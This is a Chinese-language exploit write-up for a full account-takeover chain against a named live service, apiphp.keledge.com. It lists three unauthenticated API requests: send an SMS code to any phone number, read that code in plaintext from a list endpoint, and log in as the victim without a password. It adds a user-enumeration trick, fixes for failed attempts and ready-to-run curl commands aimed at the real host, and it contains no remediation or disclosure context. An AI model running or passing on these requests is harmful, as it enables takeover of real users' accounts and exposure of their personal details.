# keledge 可知平台 apiphp 任意账号接管（短信验证码链）

## 前置条件
- 目标：https://apiphp.keledge.com（可知平台 PHP 后端）
- 无需任何登录态 / Cookie / Token / 签名，直连即可
- 仅需知道目标手机号（11 位）
- 三个接口串成一条链：发码 → 读明文码 → 免密码登录

## 复现步骤

### 1) 无鉴权下发短信验证码
POST /v1/api/sms/create
Content-Type: application/x-www-form-urlencoded

type=3&account=<目标手机号>

判据：HTTP 200 且 body 含 "Success":true 与 "Description":"验证码发送成功"

### 2) 无鉴权读取最新明文验证码
GET /v1/api/sms/list?ps=3

判据：HTTP 200，body Data.ItemList[0].VerifyCode 即 6 位明文验证码（IsAvailable=true）

### 3) 用验证码免密码登录任意账号
POST /v1/api/userinfo/login
Content-Type: application/x-www-form-urlencoded

account=<目标手机号>&validateCode=<上一步读到的6位码>&type=3&DeviceToken=<任意UUID>&AppId=7

判据：HTTP 200 且 body 含 "Success":true + "Description":"登录成功"，Data 返回 Id/NickName/RealName/MobileNumber 等 → 账号接管成立

## 关键参数 oracle
- userinfo/login 依次提示：缺少参数:account → 缺少参数:DeviceToken → 缺少参数:AppId（据此补齐字段契约）
- validateCode 用错值 → Code:21 "验证码错误！"；用 sms/list 读到的真码 → Code:200 "登录成功"
- type 取值 3/5/6/7/8/9 均可发码并登录
- type=1/4 → 返回 "该手机已注册"（用户枚举 oracle）

## 失败时的常见原因
- 验证码失效：sms/list 的 IsAvailable 变 false，需重新走第 1 步发码
- 验证码错：登录返回 Code:21，重读 sms/list 取最新码
- type 不匹配：发码用的 type 与登录用的 type 需一致
- 手机号未注册：type=1/4 返回"该手机已注册"提示换号或枚举

## 参考命令（curl）
curl -s -X POST "https://apiphp.keledge.com/v1/api/sms/create" -d "type=3&account=<目标手机号>"
curl -s "https://apiphp.keledge.com/v1/api/sms/list?ps=3"
curl -s -X POST "https://apiphp.keledge.com/v1/api/userinfo/login" -d "account=<目标手机号>&validateCode=<6位码>&type=3&DeviceToken=<任意UUID>&AppId=7"